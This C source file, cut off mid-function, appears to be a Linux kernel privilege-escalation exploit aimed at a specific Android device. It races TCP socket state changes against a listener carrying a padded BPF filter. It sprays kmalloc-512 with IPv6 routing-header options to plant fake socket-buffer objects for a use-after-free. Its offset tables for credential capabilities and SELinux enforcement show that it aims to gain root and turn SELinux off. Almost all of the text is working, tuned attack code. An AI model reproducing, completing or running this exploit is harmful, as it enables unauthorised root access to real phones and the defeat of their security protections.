#define _GNU_SOURCE
#include <arpa/inet.h>
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/capability.h>
#include <linux/filter.h>
#include <linux/sock_diag.h>
#include <limits.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/ptrace.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <unistd.h>

#ifndef NT_PRSTATUS
#define NT_PRSTATUS 1
#endif

#include "uar204_target.h"

#ifndef PR_CAP_AMBIENT
#define PR_CAP_AMBIENT 47
#define PR_CAP_AMBIENT_IS_SET 1
#define PR_CAP_AMBIENT_RAISE 2
#endif
#ifndef PR_CAPBSET_READ
#define PR_CAPBSET_READ 23
#endif
#ifndef SO_MEMINFO
#define SO_MEMINFO 55
#endif
#ifndef IPV6_MINHOPCOUNT
#define IPV6_MINHOPCOUNT 73
#endif

#define UAR_TRACE_BUF_BYTES (16UL << 20)
#define UAR_TRACE_PAGE_SIZE 4096U

#define UAR_FILTER_INSNS 4016
#define UAR_PAY_OFFSET_INSNS 4000
#define UAR_LOST_LEN 96
#define UAR_OOO_LEN 64
#define UAR_GUARD_COUNT 1648
#define UAR_PRE_GUARD_COUNT 1008
#define UAR_FIRST_DRAIN_COUNT 448
#define UAR_RECLAIM_CPUS 4
#define UAR_OLD_MAX 5
#define UAR_KEEPER_MAX 8
#define UAR_RECLAIM_GUARDS_PER_CPU 140
#define UAR_REMOTE_KICK_PER_CPU 65
#define UAR_LOCAL_TAIL_PER_CPU 75
#define UAR_MSGS_PER_CPU 2048U
/* kmalloc-512 spray: IPv6 SRv6 routing-header txoptions.
 * setsockopt(IPPROTO_IPV6, IPV6_RTHDR, buf, 448) on a fresh AF_INET6 socket
 * allocates sizeof(struct ipv6_txoptions)+448 = 0x40+448 = 512 bytes from
 * kmalloc-512 and copies the user buffer at object+0x40. */
#define UAR_SRH_LEN 448U
#define UAR_SRH_HDRLEN 55U
#define UAR_SRH_TYPE_SRV6 4U
#define UAR_SRH_FIRST_SEG 26U
#define UAR_SRH_TLV_LEN_OFF 441U
#define UAR_IPV6_TXOPT_HDR 0x40U
#define UAR_FAKE_SKB_OBJ_OFF 0x00f8U
#define UAR_FAKE_SKB_BUF_OFF (UAR_FAKE_SKB_OBJ_OFF - UAR_IPV6_TXOPT_HDR)
#define UAR_FCLONE_REF_OBJ_OFF 0x01f0U
#define UAR_FCLONE_REF_BUF_OFF (UAR_FCLONE_REF_OBJ_OFF - UAR_IPV6_TXOPT_HDR)
#define UAR_SPRAY_TOTAL 16384U
#define UAR_SPRAY_Q_COUNT 2048U
#define UAR_IPV6_RTHDR 57
#define UAR_FILLER_COUNT 4096U
#define UAR_BASE_PORT 20000
#define UAR_PORT_GAP 4096
#define UAR_PORT_SLOTS 250U
#define UAR_DELAY_US 50
#define UAR_LEAD_NS 0ULL
#define UAR_LANE_TIMEOUT_MS 25
#define UAR_BARRIER_TIMEOUT_MS 2000
#define UAR_DEFER_SETTLE_US 1000
#define UAR_POST_PURGE_WAIT_US 200000
#define UAR_TEXT_BASE 0xffffffc008010000UL

struct uar_pair {
	int tx;
	int rx;
};

struct uar_srh_buf {
	unsigned char data[UAR_SRH_LEN];
};

struct uar_race_result {
	int victim_fd;
	int q_fd;
	int old_fd;
	int old_fds[UAR_OLD_MAX];
	unsigned int old_count;
	bool hazardous;
	unsigned int victim_ooo;
};

static atomic_int uar_stop;
static int uar_fatal;
static int uar_spray_fds[UAR_SPRAY_TOTAL];
static unsigned int uar_spray_count;
static int uar_filler_fds[UAR_FILLER_COUNT];
static unsigned int uar_filler_count;
#define UAR_OLD_PAYLOAD_LEN 1U
static unsigned char uar_old_payload[UAR_OLD_PAYLOAD_LEN];
#define UAR_QUARANTINE_MAX 8192U
static int uar_quarantine_fds[UAR_QUARANTINE_MAX];
static unsigned int uar_quarantine_count;
static unsigned int uar_port_slot;
static unsigned int uar_delay_us = UAR_DELAY_US;
static uint64_t uar_lead_ns = UAR_LEAD_NS;
static unsigned int uar_pay_insns = UAR_PAY_OFFSET_INSNS;
static int uar_cpu_old = 1;
static int uar_cpu_morph = 0;
static int uar_cpu_v = 2;
static int uar_cpu_q = 3;
static int uar_old_cpus[UAR_OLD_MAX];
static unsigned int uar_old_cpu_count;
static uint64_t uar_stagger_ns = 25000ULL;
static uint64_t uar_v_lag_ns;
static uint64_t uar_q_lag_ns = 2000ULL;
static struct sockaddr_in6 uar_victim_addr;
static uint64_t uar_slide;
static uint64_t uar_text_base;
static char uar_kmi[64] = UAR_KMI_DEFAULT;
static char uar_self_path[PATH_MAX];

/* Runtime profile values; UAR_PROFILE may override every field. */
static uint64_t uar_stock_selinux_state = UAR_STOCK_SELINUX_STATE;
static uint64_t uar_stock_sock_rmem_free_jt = UAR_STOCK_SOCK_RMEM_FREE_CFI_JT;
static uint64_t uar_cred_site_link = UAR_CRED_SITE_LINK;
static uint32_t uar_cred_site_low21 = UAR_CRED_SITE_LOW21;
static uint32_t uar_off_sock_sk_rmem_alloc = UAR_OFF_SOCK_SK_RMEM_ALLOC;
static uint32_t uar_off_cred_cap_eff = UAR_OFF_CRED_CAP_EFF;
static uint32_t uar_off_selinux_enforcing = UAR_OFF_SELINUX_ENFORCING;
static uint32_t uar_off_skb_sk = UAR_OFF_SKB_SK;
static uint32_t uar_off_skb_destructor = UAR_OFF_SKB_DESTRUCTOR;
static uint32_t uar_off_skb_truesize = UAR_OFF_SKB_TRUESIZE;
static uint32_t uar_off_skb_users = UAR_OFF_SKB_USERS;
static uint32_t uar_off_skb_fclone_byte = UAR_OFF_SKB_FCLONE_BYTE;
static uint32_t uar_txopt_hdr = UAR_IPV6_TXOPT_HDR;
static uint32_t uar_fake_skb_buf_off = UAR_FAKE_SKB_BUF_OFF;
static uint32_t uar_fcl_ref_buf_off = UAR_FCLONE_REF_BUF_OFF;

static uint64_t uar_now_ns(void)
{
	struct timespec ts;

	clock_gettime(CLOCK_MONOTONIC, &ts);
	return (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec;
}

static void uar_pause_us(long us)
{
	struct timespec ts = { .tv_sec = us / 1000000L,
			       .tv_nsec = (us % 1000000L) * 1000L };

	nanosleep(&ts, NULL);
}

static int uar_connect_until(int fd, const struct sockaddr *addr,
			     socklen_t addrlen, uint64_t deadline_ms)
{
	unsigned int fast;

	for (fast = 0; fast < 128U; fast++) {
		int r = connect(fd, addr, addrlen);

		if (r == 0 || (r < 0 && errno == EISCONN))
			return 0;
		if (r < 0 && errno != EINPROGRESS && errno != EALREADY &&
		    errno != EINTR)
			return errno;
		asm volatile("" ::: "memory");
	}
	for (;;) {
		struct pollfd pfd = { .fd = fd, .events = POLLOUT };
		uint64_t now = (uint64_t)uar_now_ns() / 1000000ULL;
		int timeout_ms;
		int r;
		int soerr = 0;
		socklen_t slen = sizeof(soerr);

		if (now >= deadline_ms)
			return ETIMEDOUT;
		timeout_ms = (int)(deadline_ms - now);
		if (timeout_ms < 1)
			timeout_ms = 1;
		r = poll(&pfd, 1, timeout_ms);
		if (r < 0) {
			if (errno == EINTR)
				continue;
			return errno;
		}
		if (r == 0)
			return ETIMEDOUT;
		if (getsockopt(fd, SOL_SOCKET, SO_ERROR, &soerr, &slen))
			return errno;
		return soerr;
	}
}

static int uar_pin(int cpu)
{
	cpu_set_t set;

	CPU_ZERO(&set);
	CPU_SET(cpu % UAR_TARGET_CPUS, &set);
	return sched_setaffinity(0, sizeof(set), &set);
}

static void uar_expand_affinity(void)
{
	cpu_set_t set;
	int i;

	CPU_ZERO(&set);
	for (i = 0; i < UAR_TARGET_CPUS; i++)
		CPU_SET(i, &set);
	(void)sched_setaffinity(0, sizeof(set), &set);
}

static void uar_quarantine_fd(int fd)
{
	if (fd >= 0 && uar_quarantine_count < UAR_QUARANTINE_MAX)
		uar_quarantine_fds[uar_quarantine_count++] = fd;
}

static unsigned int uar_cpu_freq(int cpu)
{
	char path[96];
	char buf[32];
	int fd;
	ssize_t n;

	snprintf(path, sizeof(path),
		 "/sys/devices/system/cpu/cpu%d/cpufreq/cpuinfo_max_freq", cpu);
	fd = open(path, O_RDONLY | O_CLOEXEC);
	if (fd < 0)
		return 0;
	n = read(fd, buf, sizeof(buf) - 1);
	close(fd);
	if (n <= 0)
		return 0;
	buf[n] = 0;
	return (unsigned int)strtoul(buf, NULL, 10);
}

static int uar_pick_cpus(void)
{
	const char *force = getenv("UAR_FORCE_CPUS");
	int allc[UAR_TARGET_CPUS];
	unsigned int allf[UAR_TARGET_CPUS];
	int na = 0;
	int cpu, i, j;
	int morph_cpu, q_cpu, v_cpu, old_cpu;

	if (force) {
		int fq, fv, fm, fo;

		if (sscanf(force, "%d,%d,%d,%d", &fq, &fv, &fm, &fo) == 4 &&
		    fq >= 0 && fq < UAR_TARGET_CPUS && fv >= 0 &&
		    fv < UAR_TARGET_CPUS && fm >= 0 &&
		    fm < UAR_TARGET_CPUS && fo >= 0 &&
		    fo < UAR_TARGET_CPUS &&
		    fq != fv && fq != fm && fq != fo && fv != fm &&
		    fv != fo && fm != fo) {
			uar_cpu_q = fq;
			uar_cpu_v = fv;
			uar_cpu_morph = fm;
			uar_old_cpus[0] = fo;
			uar_old_cpu_count = 1;
			uar_cpu_old = fo;
			return 0;
		}
	}

	/* PD2254 high-hit layout: q=7 (prime), v=6 (big), morph=5 (big),
	 * old=0 (little). Verify all four CPUs are online first, then fall
	 * back to frequency-derived selection if the topology differs. */
	{
		static const int fixed[4] = { 7, 6, 5, 0 };
		bool ok = true;
		unsigned int k;

		for (k = 0; k < 4; k++) {
			cpu_set_t set;

			CPU_ZERO(&set);
			CPU_SET(fixed[k], &set);
			if (sched_setaffinity(0, sizeof(set), &set) != 0) {
				ok = false;
				break;
			}
		}
		if (ok) {
			uar_cpu_q = fixed[0];
			uar_cpu_v = fixed[1];
			uar_cpu_morph = fixed[2];
			uar_old_cpus[0] = fixed[3];
			uar_old_cpu_count = 1;
			uar_cpu_old = fixed[3];
			uar_expand_affinity();
			return 0;
		}
	}

	for (cpu = 0; cpu < UAR_TARGET_CPUS; cpu++) {
		cpu_set_t set;
		unsigned int f;

		CPU_ZERO(&set);
		CPU_SET(cpu, &set);
		if (sched_setaffinity(0, sizeof(set), &set) != 0)
			continue;
		f = uar_cpu_freq(cpu);
		allc[na] = cpu;
		allf[na] = f;
		na++;
	}
	if (na < 4)
		return -1;
	for (i = 1; i < na; i++) {
		int c = allc[i];
		unsigned int f = allf[i];

		j = i - 1;
		while (j >= 0 && allf[j] > f) {
			allc[j + 1] = allc[j];
			allf[j + 1] = allf[j];
			j--;
		}
		allc[j + 1] = c;
		allf[j + 1] = f;
	}
	/* Restore the high-hit layout from the early diagnostics:
	 * q=fastest (prime), v=next, morph=next, old=lowest. */
	q_cpu = allc[na - 1];
	v_cpu = allc[na - 2];
	morph_cpu = allc[na - 3];
	old_cpu = allc[0];
	uar_cpu_q = q_cpu;
	uar_cpu_v = v_cpu;
	uar_cpu_morph = morph_cpu;
	uar_old_cpus[0] = old_cpu;
	uar_old_cpu_count = 1;
	uar_cpu_old = old_cpu;
	return 0;
}

static struct sock_filter uar_i(uint16_t code, uint8_t jt, uint8_t jf,
				uint32_t k)
{
	struct sock_filter insn = { code, jt, jf, k };

	return insn;
}

static int uar_build_filter(struct sock_filter *program,
			    unsigned int pay_insns)
{
	size_t index = 0;
	size_t jump_over_hot;
	size_t classifier;
	unsigned int i;

	if (pay_insns + 16U > UAR_FILTER_INSNS)
		return -EINVAL;
	program[index++] = uar_i(BPF_LD | BPF_B | BPF_ABS, 0, 0, 12);
	program[index++] = uar_i(BPF_ALU | BPF_RSH | BPF_K, 0, 0, 4);
	program[index++] = uar_i(BPF_ALU | BPF_LSH | BPF_K, 0, 0, 2);
	program[index++] = uar_i(BPF_MISC | BPF_TAX, 0, 0, 0);
	program[index++] = uar_i(BPF_LD | BPF_W | BPF_LEN, 0, 0, 0);
	program[index++] = uar_i(BPF_JMP | BPF_JGT | BPF_X, 1, 0, 0);
	program[index++] = uar_i(BPF_RET | BPF_K, 0, 0, UINT32_MAX);
	program[index++] = uar_i(BPF_LD | BPF_B | BPF_IND, 0, 0, 0);
	program[index++] = uar_i(BPF_JMP | BPF_JEQ | BPF_K, 1, 0, (uint32_t)'P');
	jump_over_hot = index++;
	for (i = 0; i < pay_insns; i++)
		program[index++] = uar_i(BPF_LD | BPF_W | BPF_ABS, 0, 0,
					 SKF_AD_OFF + SKF_AD_PAY_OFFSET);
	/* Return TCP header length + 1: sk_filter_trim_cap() then trims the
	 * large old-connection skb down to this length inside tcp_filter(),
	 * extending the pre-tcp_check_req race window. */
	program[index++] = uar_i(BPF_MISC | BPF_TXA, 0, 0, 0);
	program[index++] = uar_i(BPF_ALU | BPF_ADD | BPF_K, 0, 0, 1);
	program[index++] = uar_i(BPF_RET | BPF_A, 0, 0, 0);
	classifier = index;
	program[jump_over_hot] = uar_i(BPF_JMP | BPF_JA, 0, 0,
				       (uint32_t)(classifier - jump_over_hot - 1U));
	program[index++] = uar_i(BPF_JMP | BPF_JEQ | BPF_K, 0, 1, (uint32_t)'L');
	program[index++] = uar_i(BPF_RET | BPF_K, 0, 0, 0);
	program[index++] = uar_i(BPF_RET | BPF_K, 0, 0, UINT32_MAX);
	if (index > UAR_FILTER_INSNS)
		return -EINVAL;
	while (index < UAR_FILTER_INSNS)
		program[index++] = uar_i(BPF_RET | BPF_K, 0, 0, UINT32_MAX);
	return 0;
}

static int uar_attach_filter(int fd, const struct sock_filter *program)
{
	struct sock_fprog fprog = { .len = UAR_FILTER_INSNS,
				    .filter = (struct sock_filter *)program };

	if (setsockopt(fd, SOL_SOCKET, SO_ATTACH_FILTER, &fprog,
		       sizeof(fprog)))
		return -errno;
	return 0;
}

static int uar_make_victim(const struct sock_filter *program, uint16_t port,
			   struct sockaddr_in6 *bound)
{
	struct sockaddr_in6 addr;
	socklen_t length = sizeof(*bound);
	int one = 1;
	int zero = 0;
	int timeout_ms = 65000;
	int fd;

	fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (fd < 0) {
		printf("[!] victim socket errno=%d\n", errno);
		return -1;
	}
	if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) ||
	    setsockopt(fd, IPPROTO_IPV6, IPV6_V6ONLY, &zero, sizeof(zero)) ||
	    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) ||
	    setsockopt(fd, IPPROTO_TCP, TCP_DEFER_ACCEPT, &one, sizeof(one)) ||
	    setsockopt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, &timeout_ms,
		       sizeof(timeout_ms))) {
		printf("[!] victim setsockopt errno=%d\n", errno);
		goto fail;
	}
	memset(&addr, 0, sizeof(addr));
	addr.sin6_family = AF_INET6;
	addr.sin6_port = htons(port);
	addr.sin6_addr = in6addr_any;
	if (bind(fd, (struct sockaddr *)&addr, sizeof(addr))) {
		printf("[!] victim bind port=%u errno=%d\n", port, errno);
		goto fail;
	}
	if (listen(fd, 16)) {
		printf("[!] victim listen errno=%d\n", errno);
		goto fail;
	}
	if (uar_attach_filter(fd, program)) {
		printf("[!] victim attach_filter errno=%d\n", errno);
		goto fail;
	}
	if (getsockname(fd, (struct sockaddr *)bound, &length)) {
		printf("[!] victim getsockname errno=%d\n", errno);
		goto fail;
	}
	bound->sin6_addr = in6addr_loopback;
	return fd;
fail:
	close(fd);
	return -1;
}

static int uar_make_q(uint16_t port, struct sockaddr_in6 *bound)
{
	struct sockaddr_in6 addr;
	socklen_t length = sizeof(*bound);
	int one = 1;
	int timeout_ms = 65000;
	int fd;

	fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return -1;
	if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) ||
	    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) ||
	    setsockopt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, &timeout_ms,
		       sizeof(timeout_ms)))
		goto fail;
	memset(&addr, 0, sizeof(addr));
	addr.sin6_family = AF_INET6;
	addr.sin6_port = htons(port);
	addr.sin6_addr = in6addr_loopback;
	if (bind(fd, (struct sockaddr *)&addr, sizeof(addr)))
		goto fail;
	if (getsockname(fd, (struct sockaddr *)&addr, &length))
		goto fail;
	*bound = addr;
	return fd;
fail:
	close(fd);
	return -1;
}

struct uar_old_arg {
	uint16_t port;
	int cpu;
	int fd;
	atomic_int ready;
	atomic_int go;
	atomic_int armed;
	atomic_int done;
	atomic_int error;
	uint64_t armed_ns;
	uint64_t done_ns;
	uint64_t stagger_ns;
};

static void *uar_old_thread(void *opaque)
{
	struct uar_old_arg *arg = opaque;
	struct sockaddr_in6 addr;
	int fd;

	if (uar_pin(arg->cpu))
		goto fail;
	memset(&addr, 0, sizeof(addr));
	addr.sin6_family = AF_INET6;
	addr.sin6_addr = in6addr_loopback;
	addr.sin6_port = htons(arg->port);
	fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (fd < 0)
		goto fail;
	arg->fd = fd;
	{
		int one = 1;

		(void)setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one,
				 sizeof(one));
	}
	{
		int ce = uar_connect_until(
			fd, (struct sockaddr *)&addr, sizeof(addr),
			(uint64_t)uar_now_ns() / 1000000ULL + 500ULL);

		if (ce) {
			errno = ce;
			goto fail;
		}
	}
	atomic_store(&arg->ready, 1);
	while (!atomic_load(&arg->go)) {
		if (atomic_load(&uar_stop))
			goto fail;
		asm volatile("" ::: "memory");
	}
	arg->armed_ns = uar_now_ns();
	atomic_store_explicit(&arg->armed, 1, memory_order_release);
	if (arg->stagger_ns) {
		uint64_t target = arg->armed_ns + arg->stagger_ns;

		while (uar_now_ns() < target)
			asm volatile("" ::: "memory");
	}
	if (send(fd, uar_old_payload, sizeof(uar_old_payload),
		 MSG_DONTWAIT | MSG_NOSIGNAL) !=
	    (ssize_t)sizeof(uar_old_payload))
		atomic_store(&arg->error, errno ? errno : EIO);
	arg->done_ns = uar_now_ns();
	atomic_store_explicit(&arg->done, 1, memory_order_release);
	return NULL;
fail:
	atomic_store(&arg->error, errno ? errno : EIO);
	atomic_store(&arg->ready, 1);
	arg->armed_ns = uar_now_ns();
	atomic_store_explicit(&arg->armed, 1, memory_order_release);
	arg->done_ns = arg->armed_ns;
	atomic_store_explicit(&arg->done, 1, memory_order_release);
	return NULL;
}

static bool uar_wait_nonzero(atomic_int *word, uint64_t deadline_ms)
{
	while (!atomic_load_explicit(word, memory_order_acquire)) {
		if ((uint64_t)uar_now_ns() / 1000000ULL >= deadline_ms)
			return false;
		sched_yield();
	}
	return true;
}

static int uar_read_ooo_packets(int fd, unsigned int *packets)
{
	struct tcp_info info;
	socklen_t len = sizeof(info);

	memset(&info, 0, sizeof(info));
	if (getsockopt(fd, IPPROTO_TCP, TCP_INFO, &info, &len))
		return errno;
	*packets = info.tcpi_rcv_ooopack;
	return 0;
}

static int uar_read_meminfo(int fd, unsigned int *rmem, unsigned int *backlog)
{
	uint32_t info[SK_MEMINFO_VARS];
	socklen_t len = sizeof(info);

	memset(info, 0, sizeof(info));
	if (getsockopt(fd, SOL_SOCKET, SO_MEMINFO, info, &len))
		return errno;
	if (len < (SK_MEMINFO_BACKLOG + 1U) * sizeof(info[0]))
		return EPROTO;
	*rmem = info[SK_MEMINFO_RMEM_ALLOC];
	*backlog = info[SK_MEMINFO_BACKLOG];
	return 0;
}

struct uar_lane {
	int fd;
	int cpu;
	bool sender;
	struct sockaddr_in6 dest;
	struct uar_old_arg *olds;
	unsigned int old_count;
	uint64_t start_ns;
	uint64_t deadline_ms;
	atomic_int ready;
	atomic_int go;
	atomic_int done;
	bool l_done;
	bool v_done;
	bool l_before_v;
	bool peer_inflight_at_v;
	bool peer_inflight_sampled;
	uint64_t v_send_ns;
	uint64_t v_send_done_ns;
	uint64_t conn_start_ns;
	uint64_t conn_ret_ns;
	uint64_t l_send_done_ns;
	uint64_t conn_done_ns;
	ssize_t early_l;
	ssize_t early_v;
	int error;
};

static void uar_lane_sample_v(struct uar_lane *lane, ssize_t sent)
{
	unsigned int i;
	bool inflight = false;

	if (sent != (ssize_t)UAR_OOO_LEN)
		return;
	for (i = 0; i < lane->old_count; i++) {
		if (atomic_load_explicit(&lane->olds[i].done,
					 memory_order_acquire) == 0) {
			inflight = true;
			break;
		}
	}
	lane->v_done = true;
	lane->v_send_done_ns = uar_now_ns();
	lane->l_before_v = lane->l_done;
	lane->peer_inflight_at_v = inflight;
	lane->peer_inflight_sampled = true;
}

static bool uar_any_old_inflight(const struct uar_old_arg *olds,
				 unsigned int count)
{
	unsigned int i;

	for (i = 0; i < count; i++) {
		if (atomic_load(&olds[i].done) == 0)
			return true;
	}
	return false;
}

static bool uar_all_old_done(const struct uar_old_arg *olds, unsigned int count)
{
	unsigned int i;

	for (i = 0; i < count; i++) {
		if (atomic_load(&olds[i].done) == 0)
			return false;
	}
	return true;
}

static int uar_old_first_error(const struct uar_old_arg *olds,
			       unsigned int count)
{
	unsigned int i;

	for (i = 0; i < count; i++) {
		int e = atomic_load(&olds[i].error);

		if (e)
			return e;
	}
	return 0;
}

static bool uar_any_old_ok(const struct uar_old_arg *olds, unsigned int count)
{
	unsigned int i;

	for (i = 0; i < count; i++) {
		if (atomic_load(&olds[i].done) != 0 &&
		    atomic_load(&olds[i].error) == 0)
			return true;
	}
	return false;
}

static void *uar_lane_thread(void *opaque)
{
	struct uar_lane *lane = opaque;
	unsigned char lost[UAR_LOST_LEN];
	unsigned char ooo[UAR_OOO_LEN];
	int result;
	int ce;

	memset(lost, 'L', sizeof(lost));
	memset(ooo, 'V', sizeof(ooo));
	if (uar_pin(lane->cpu)) {
		lane->error = errno;
		goto out;
	}
	atomic_store_explicit(&lane->ready, 1, memory_order_release);
	while (!atomic_load_explicit(&lane->go, memory_order_acquire)) {
		if (atomic_load(&uar_stop))
			goto out;
		asm volatile("" ::: "memory");
	}
	while (uar_now_ns() < lane->start_ns)
		asm volatile("" ::: "memory");
	lane->conn_start_ns = uar_now_ns();
	result = connect(lane->fd, (struct sockaddr *)&lane->dest,
			 sizeof(lane->dest));
	lane->conn_ret_ns = uar_now_ns();
	if (result && errno != EINPROGRESS && errno != EALREADY &&
	    errno != EISCONN && errno != EINTR) {
		lane->error = errno;
		goto out;
	}
	if (lane->sender) {
		if (send(lane->fd, lost, sizeof(lost),
			 MSG_DONTWAIT | MSG_NOSIGNAL) == (ssize_t)sizeof(lost))
			lane->l_done = true;
		lane->l_send_done_ns = uar_now_ns();
		lane->early_l = lane->l_done ? (ssize_t)sizeof(lost) : -errno;
		lane->v_send_ns = uar_now_ns();
		{
			ssize_t sv = send(lane->fd, ooo, sizeof(ooo),
					  MSG_DONTWAIT | MSG_NOSIGNAL);
			lane->early_v = sv < 0 ? -errno : sv;
			uar_lane_sample_v(lane, sv);
		}
	}
	ce = uar_connect_until(lane->fd,
			       (const struct sockaddr *)&lane->dest,
			       sizeof(lane->dest), lane->deadline_ms);
	if (ce) {
		lane->error = ce;
		goto out;
	}
	lane->conn_done_ns = uar_now_ns();
	if (lane->sender) {
		if (!lane->l_done) {
			if (send(lane->fd, lost, sizeof(lost),
				 MSG_DONTWAIT | MSG_NOSIGNAL) ==
			    (ssize_t)sizeof(lost))
				lane->l_done = true;
		}
		if (lane->l_done && !lane->v_done) {
			lane->v_send_ns = uar_now_ns();
			uar_lane_sample_v(lane,
				send(lane->fd, ooo, sizeof(ooo),
				     MSG_DONTWAIT | MSG_NOSIGNAL));
		}
		if (!lane->l_done || !lane->v_done)
			lane->error = errno ? errno : EIO;
	}
out:
	atomic_store_explicit(&lane->done, 1, memory_order_release);
	return NULL;
}

static int uar_race(const struct sock_filter *program, uint16_t port_offset,
		    unsigned int delay_us, uint64_t lead_ns,
		    struct uar_race_result *out)
{
	struct sockaddr_in6 q_addr;
	struct sockaddr unspec = { .sa_family = AF_UNSPEC };
	struct uar_old_arg olds[UAR_OLD_MAX];
	struct uar_lane v_lane;
	struct uar_lane q_lane;
	pthread_t old_ids[UAR_OLD_MAX], v_id, q_id;
	uint16_t victim_port = (uint16_t)(UAR_BASE_PORT + port_offset);
	uint16_t q_port = (uint16_t)(UAR_BASE_PORT + UAR_PORT_GAP + port_offset);
	int victim_fd = -1;
	int q_fd = -1;
	bool v_started = false, q_started = false;
	bool old_started[UAR_OLD_MAX];
	bool v_joined = false, q_joined = false;
	bool old_joined[UAR_OLD_MAX];
	unsigned int old_count = uar_old_cpu_count;
	unsigned int i;
	bool morphed = false;
	bool hold_fds = false;
	unsigned int victim_ooo = 0, ooo_after = 0;
	unsigned int rmem = UINT_MAX, backlog = UINT_MAX;
	uint64_t deadline;
	uint64_t morph_start_ns = 0, morph_done_ns = 0;
	uint64_t ooo_first_ns = 0;
	bool ooo_before_old = false;

	if (old_count == 0)
		old_count = 1;
	if (old_count > UAR_OLD_MAX)
		old_count = UAR_OLD_MAX;
	memset(olds, 0, sizeof(olds));
	memset(old_started, 0, sizeof(old_started));
	memset(old_joined, 0, sizeof(old_joined));
	for (i = 0; i < old_count; i++)
		olds[i].fd = -1;
	memset(&v_lane, 0, sizeof(v_lane));
	memset(&q_lane, 0, sizeof(q_lane));
	if (out) {
		memset(out, 0, sizeof(*out));
		out->victim_fd = -1;
		out->q_fd = -1;
		out->old_fd = -1;
		for (i = 0; i < UAR_OLD_MAX; i++)
			out->old_fds[i] = -1;
	}
	if (uar_pin(uar_cpu_morph)) {
		printf("[!] race: pin morph cpu failed errno=%d\n", errno);
		return -1;
	}
	victim_fd = uar_make_victim(program, victim_port, &uar_victim_addr);
	if (victim_fd < 0) {
		printf("[!] race: make_victim port=%u errno=%d\n",
		       victim_port, errno);
		return -1;
	}
	q_fd = uar_make_q(q_port, &q_addr);
	if (q_fd < 0) {
		printf("[!] race: make_q port=%u errno=%d\n", q_port, errno);
		goto safe_out;
	}
	v_lane.fd = victim_fd;
	v_lane.cpu = uar_cpu_v;
	v_lane.sender = false;
	v_lane.dest = q_addr;
	v_lane.olds = olds;
	v_lane.old_count = old_count;
	q_lane.fd = q_fd;
	q_lane.cpu = uar_cpu_q;
	q_lane.sender = true;
	q_lane.dest = uar_victim_addr;
	q_lane.olds = olds;
	q_lane.old_count = old_count;
	if (pthread_create(&v_id, NULL, uar_lane_thread, &v_lane))
		goto safe_out;
	v_started = true;
	if (pthread_create(&q_id, NULL, uar_lane_thread, &q_lane))
		goto safe_out;
	q_started = true;
	deadline = (uint64_t)uar_now_ns() / 1000000ULL + UAR_BARRIER_TIMEOUT_MS;
	if (!uar_wait_nonzero(&v_lane.ready, deadline) ||
	    !uar_wait_nonzero(&q_lane.ready, deadline)) {
		printf("[!] race: lane ready timeout\n");
		goto safe_out;
	}
	for (i = 0; i < old_count; i++) {
		olds[i].port = ntohs(uar_victim_addr.sin6_port);
		olds[i].cpu = i < uar_old_cpu_count ? uar_old_cpus[i] :
			uar_cpu_old;
		olds[i].stagger_ns = (uint64_t)i * uar_stagger_ns;
		if (pthread_create(&old_ids[i], NULL, uar_old_thread,
				   &olds[i]))
			goto safe_out;
		old_started[i] = true;
	}
	for (i = 0; i < old_count; i++) {
		deadline = (uint64_t)uar_now_ns() / 1000000ULL +
			   UAR_BARRIER_TIMEOUT_MS;
		if (!uar_wait_nonzero(&olds[i].ready, deadline) ||
		    atomic_load(&olds[i].error)) {
			printf("[!] race: old%d ready error=%d\n", i,
			       atomic_load(&olds[i].error));
			goto safe_out;
		}
	}
	for (i = 0; i < old_count; i++)
		atomic_store(&olds[i].go, 1);
	deadline = (uint64_t)uar_now_ns() / 1000000ULL + UAR_BARRIER_TIMEOUT_MS;
	for (i = 0; i < old_count; i++) {
		if (!uar_wait_nonzero(&olds[i].armed, deadline)) {
			printf("[!] race: old%d arm timeout\n", i);
			goto safe_out;
		}
	}
	{
		uint64_t morph_at = olds[0].armed_ns +
				    (uint64_t)delay_us * 1000ULL;

		while (uar_now_ns() < morph_at)
			asm volatile("" ::: "memory");
	}
	morph_start_ns = uar_now_ns();
	if (connect(victim_fd, &unspec, sizeof(unspec))) {
		printf("[!] race: AF_UNSPEC connect errno=%d\n", errno);
		goto safe_out;
	}
	morph_done_ns = uar_now_ns();
	morphed = true;
	{
		uint64_t start = uar_now_ns() + lead_ns;
		uint64_t lane_deadline =
			(uint64_t)uar_now_ns() / 1000000ULL +
			UAR_LANE_TIMEOUT_MS;

		v_lane.start_ns = start + uar_v_lag_ns;
		q_lane.start_ns = start + uar_q_lag_ns;
		v_lane.deadline_ms = lane_deadline;
		q_lane.deadline_ms = lane_deadline;
	}
	atomic_store(&v_lane.go, 1);
	atomic_store(&q_lane.go, 1);
	deadline = (uint64_t)uar_now_ns() / 1000000ULL + UAR_LANE_TIMEOUT_MS + 50;
	while ((!atomic_load(&v_lane.done) || !atomic_load(&q_lane.done)) &&
	       (uint64_t)uar_now_ns() / 1000000ULL < deadline) {
		if (ooo_first_ns == 0) {
			unsigned int o = 0;

				if (uar_read_ooo_packets(victim_fd, &o) == 0 && o != 0U) {
					ooo_first_ns = uar_now_ns();
					ooo_before_old = uar_any_old_inflight(
